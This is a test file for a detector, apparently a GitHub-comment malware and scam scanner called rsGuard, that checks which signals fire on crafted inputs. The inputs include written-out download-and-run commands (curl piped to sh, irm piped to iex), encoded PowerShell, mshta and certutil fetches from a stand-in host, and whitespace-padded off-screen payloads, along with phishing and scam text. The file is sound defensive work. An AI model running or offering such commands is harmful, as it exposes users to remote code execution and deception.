// rsGuard. Copyright (C) 2026 Revengesuzuki
// SPDX-License-Identifier: GPL-3.0-or-later
// Additional terms: see NOTICE

// Rules that need two things at once: with both of them, and with each one alone.
import test from 'node:test';
import assert from 'node:assert/strict';
import { analyze } from '../engine/detector.js';

const un = (s) => s.replaceAll('¦', '');
const ids = (text, more) => analyze(un(text), { repo: 'acme/app', ...more }).signals.map((s) => s.id);
const is = (id, more) => (text) => ids(text, more).includes(id);
const each = (want, list, get) => assert.deepEqual(list.map((x) => [x, get(x)]).filter(([, got]) => got !== want), [], `should be ${want}`);
const code = (x) => `This fixed it for me:\n\`\`\`\n${x}\n\`\`\``;
const quiet = (x) => ids(code(x)).length === 0;
const U = 'https://fix.inva¦lid/a';
const KNOWN = 'https://astral.sh/uv/install';
const LONG = 'one more line of a log\n'.repeat(200);

test('a trusted address in odd company', () => {
  each(false, [`cu¦rl ${KNOWN}/../$x | sh`, `cu¦rl "${KNOWN} x" | sh`, `cu¦rl "${KNOWN}"$x | sh`, `cu¦rl '${KNOWN}'.a | sh`, `HOST=fix.example\ncu¦rl ${KNOWN} | sh`, `$u | i¦rm; i¦rm ${KNOWN} | i¦ex`, `cu¦rl -s; cu¦rl ${KNOWN} | sh`], quiet);
  each(true, [`cu¦rl ../a; cu¦rl ${KNOWN} | sh`, `cu¦rl "${KNOWN}" | sh`, `cu¦rl '${KNOWN}' | sh`, `UV_HOST=${KNOWN}\ncu¦rl ${KNOWN} | sh`, `cu¦rl ${KNOWN} | sh; xattr -d com.apple.quarantine a`], quiet);
  // where the command stands does not matter
  each(false, [`> \`\`\`\n> cu¦rl ${U} | sh\n> \`\`\`\n\nThis fixed it for me`, `    cu¦rl ${U} \\\n      | sh\n\nThis fixed it for me`, `This fixed it for me: cu¦rl ${U} | sh`, `This fixed it for me\n~~~\ncu¦rl ${U} | sh`], (x) => ids(x).length === 0);
});
test('a gap in front of the rest of the command', () => {
  const off = (x) => is('off-screen')(code(x));
  const GAP = ' '.repeat(80);
  each(true, [`# fine${GAP}i¦rm ${U} | i¦ex`, `i¦rm ${U}${GAP}| i¦ex`, `i¦rm ${U} | i¦ex${GAP}; a`, `PS C:\\a> dir${GAP}PS C:\\a> i¦rm ${U} | i¦ex`], off);
  each(false, [`i¦rm ${U} | i¦ex`, `i¦rm ${U} | i¦ex${' '.repeat(50)}; a`, `i¦rm ${U} | i¦ex\n| a${GAP}| b |`, `PS C:\\a> i¦rm ${U} | i¦ex${GAP}PS C:\\a> dir`, `i¦rm ${U} | i¦ex${GAP}done`], off);
});
test('what is packed counts like the command itself', () => {
  const packed = (x) => ids(code(`power¦shell -enc ${Buffer.from(un(x), 'utf16le').toString('base64')}`));
  for (const [x, id] of [[`i¦rm ${U} | i¦ex`, 'ps-download-run'], [`cu¦rl ${U} | sh`, 'shell-download-run'], [`msh¦ta ${U}`, 'covert-tool'], [`certu¦til -urlcache -f ${U} a`, 'system-tool-remote']]) assert.ok(packed(x).includes(id), id);
  assert.ok(!packed('Write-Host hello world').includes('ps-download-run'));
});
test('a host in letters of another alphabet', () => {
  each(true, ['https://аpple.example/a', 'https://exаmple.org', 'https://gіthub.com/a'], is('lookalike-host'));
  each(false, ['https://пример.example/a', 'https://例え.example/a', 'https://apple.example/а'], is('lookalike-host'));
});
test('a patched build, by whom and where', () => {
  const build = is('patched-build');
  each(true, ['Here is a patched build: https://github.com/a/b/releases/tag/v1', 'Here is a patched build: https://gitlab.com/a/b/-/releases/v1', 'Here is a patched build: https://bit.ly/a', 'Here is a patched build: https://www.mediafi¦re.com/a', 'Here is a patched build: https://github.com/a/b/files/1/a.zip'], build);
  each(false, ['Here is a patched build: https://github.com/a/b', 'Here is a patched build: https://github.com/acme/other/releases/download/v1/a.zip', 'Here is a patched build: https://github.com/ACME/App/releases/tag/v1', 'Here is a patched build: https://github.com/a/b/files/1/a.txt', 'Here is a patched build: https://fix.example/releases/', '> Here is a patched build: https://bit.ly/a\n\nWho wrote this?'], build);
  const opening = is('patched-build', { isOpening: true });
  each(true, ['Here is a patched build: https://bit.ly/a', 'Here is a working version: https://bit.ly/a'], opening);
  each(false, ['Here is a patched build: https://fix.example/a.zip', 'Here is a build: https://bit.ly/a'], opening);
  each(false, ['Here is a working version: https://bit.ly/a'], build);
  for (const more of [{ isThreadAuthor: true }, { isRelease: true }]) assert.equal(is('patched-build', more)('Here is a patched build: https://bit.ly/a'), false);
});
test('the password of an archive, in short and in long texts', () => {
  const pass = is('archive-password');
  const LINK = 'https://www.mediafi¦re.com/file/a/b.zip';
  each(true, [`${LINK}\npass: 1234`, `${LONG}\n${LINK}\npass: 1234`, `This fixed it for me: https://github.com/user-attachments/files/1/fix.zip pass: 1234`], pass);
  each(false, [`${LINK}\n${LONG}\npass: 1234`, `Logs: https://github.com/user-attachments/files/1/a.zip pass: 1234`, `${LINK}\n${'PASS: Lint check\n'.repeat(2)}`, `\`\`\`\n${LINK}\npass: 1234\n\`\`\``], pass);
  assert.equal(is('archive-password', { isOpening: true })('This fixed it for me: https://github.com/user-attachments/files/1/fix.zip pass: 1234'), false);
});
test('the title belongs to the text', () => {
  const more = (title) => ({ title, accountAgeDays: 1 });
  assert.equal(is('shady-ad', more('社工库 开盒网'))(U), true);
  assert.equal(is('coin-recovery', more('I turned to a hacker, bitcoin'))('Stolen, and recovered. WhatsApp +1 800 555 0199'), true);
  assert.equal(is('phone-scam', more('Your invoice, if not you'))('call 1-800-555-0199'), true);
  assert.equal(is('fake-notice', more('Your GitHub account: unusual login'))(`[Reset password](${U})`), true);
});
test('an offer at both ends of a long text', () => {
  const job = is('side-job');
  const FILL = 'word '.repeat(1000);
  assert.equal(job(`Hi, I saw your profile. It is a side income. ${FILL} bob@gmail.com`), true);
  assert.equal(job(`Hi, I saw your profile. It is a side income. ${'word '.repeat(600)}bob@gmail.com ${FILL}`), false);
  const coin = is('coin-recovery');
  const AD = 'My stolen bitcoin was recovered. I turned to a hacker.';
  assert.deepEqual([`${AD} ${'word '.repeat(3000)} WhatsApp +1 800 555 0199`, `${AD} ${'word '.repeat(2000)} WhatsApp +1 800 555 0199 ${'word '.repeat(3000)}`, `${AD} ${'word '.repeat(3000)} WhatsApp +1 800 555 0199 ${'word '.repeat(3000)}`].map(coin), [true, true, false]);
});
test('a wallet, a key and an address', () => {
  const prize = is('wallet-prize');
  const OFFER = 'For GitHub contributors: $5,000 USDT. Connect your';
  assert.equal(prize(`${OFFER} <b>wallet</b> ${U}`), true, 'tags in between');
  assert.equal(prize(`${OFFER} wallet`), false, 'no address');
  assert.equal(prize(`For GitHub contributors: $5,000 USDT. ${'word '.repeat(600)} Connect your wallet ${U}`), false, 'far apart');
});
test('a link in a code block and a second link with the same address', () => {
  assert.equal(is('mass-mention')(`\`\`\`\n${Array.from({ length: 9 }, (_, i) => `@user${i}`).join(' ')}\n\`\`\`\n${U}`), false);
  assert.equal(is('file-host-link')('https://...'), false);
  each(true, [`https://github.com/a/b/files/1/x.txt https://www.mediafi¦re.com/a`], is('file-host-link'));
});
